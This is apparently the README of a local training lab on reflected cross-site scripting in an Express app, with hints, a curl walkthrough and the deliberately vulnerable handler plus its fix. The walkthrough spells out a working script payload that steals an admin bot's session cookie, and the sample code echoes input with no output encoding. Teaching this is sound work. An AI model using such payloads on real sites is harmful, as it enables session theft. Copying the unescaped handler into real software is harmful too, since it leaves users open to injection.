# Reflected XSS — Easy

**Category:** 03-xss
**Stack:** Node.js / Express / jsdom (admin bot)
**Difficulty:** Easy — zero output encoding

## Objective

ReflectWave's search page reflects your query directly into the page with
no encoding whatsoever. Get JavaScript to execute in the context of our
security team's review bot and steal its session cookie.

Flag: `FLAG{reflected_xss_easy_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 11001
```

Visit: `http://localhost:11001`

## Why a "bot" instead of just popping an alert?

Real exploitation of reflected/stored XSS means getting a *victim's*
browser to run your code — not your own. This lab simulates that
realistically: `/report-to-admin` triggers a small headless browser
(jsdom) to visit whatever URL you submit, carrying a real, unique
session cookie that only the bot ever holds. If your payload executes
and exfiltrates that cookie back to this app, the lab proves — not just
claims — that your XSS achieves real impact. This mirrors how real bug
bounty programs validate XSS reports (many require a working PoC against
an internal review bot before they'll pay).

## Tools to Use

- **Burp Suite** (Proxy + Repeater) — to build and iterate on the payload
  against `/search` before submitting it for review
- **curl** — to submit the payload URL and poll for the solve

## Hints

1. Visit `/search?q=hello` and view source. Where does `hello` land in
   the HTML? Is it inside a tag, inside text content, inside an attribute?
2. Nothing is encoded — try `q=<b>test</b>` and see it render as bold text,
   not as literal text. That confirms raw HTML injection.
3. A `<script>` tag works here (no filter blocks it). Have it `fetch()`
   something on this same origin, passing along `document.cookie`.
4. Submit your crafted `http://localhost:11001/search?q=...` URL via
   `/report-to-admin`, then poll `/check-solve`.

## Curl Hints

```bash
# Confirm the reflection is unescaped:
curl -s "http://localhost:11001/search?q=<b>test</b>"

# The payload — steals the bot's cookie via same-origin fetch.
# Note: %2B is a URL-encoded "+" (needed so the JS string-concat
# operator survives being inside a query string).
PAYLOAD='http://localhost:11001/search?q=<script>fetch("/exfil?stolen="%2Bdocument.cookie)</script>'

curl -s -X POST http://localhost:11001/report-to-admin \
  --data-urlencode "url=$PAYLOAD"

sleep 2
curl -s http://localhost:11001/check-solve
```

## What's Actually Happening (read after solving)

```js
app.get('/search', (req, res) => {
  const q = req.query.q || '';
  res.send(`... You searched for: ${q} ...`);   // 🚨 no encoding at all
});
```

Anything in `q` becomes literal HTML/JS in the response. The real fix is
context-aware output encoding — HTML-entity-encode anything placed into
HTML body content (`<`, `>`, `&`, `"`, `'`), ideally via a templating
engine that does this automatically (most modern frameworks escape by
default; this bug class mostly survives in hand-rolled string
concatenation like this one, or when a developer explicitly opts out of
an auto-escaping template with a "raw"/"unsafe" helper).
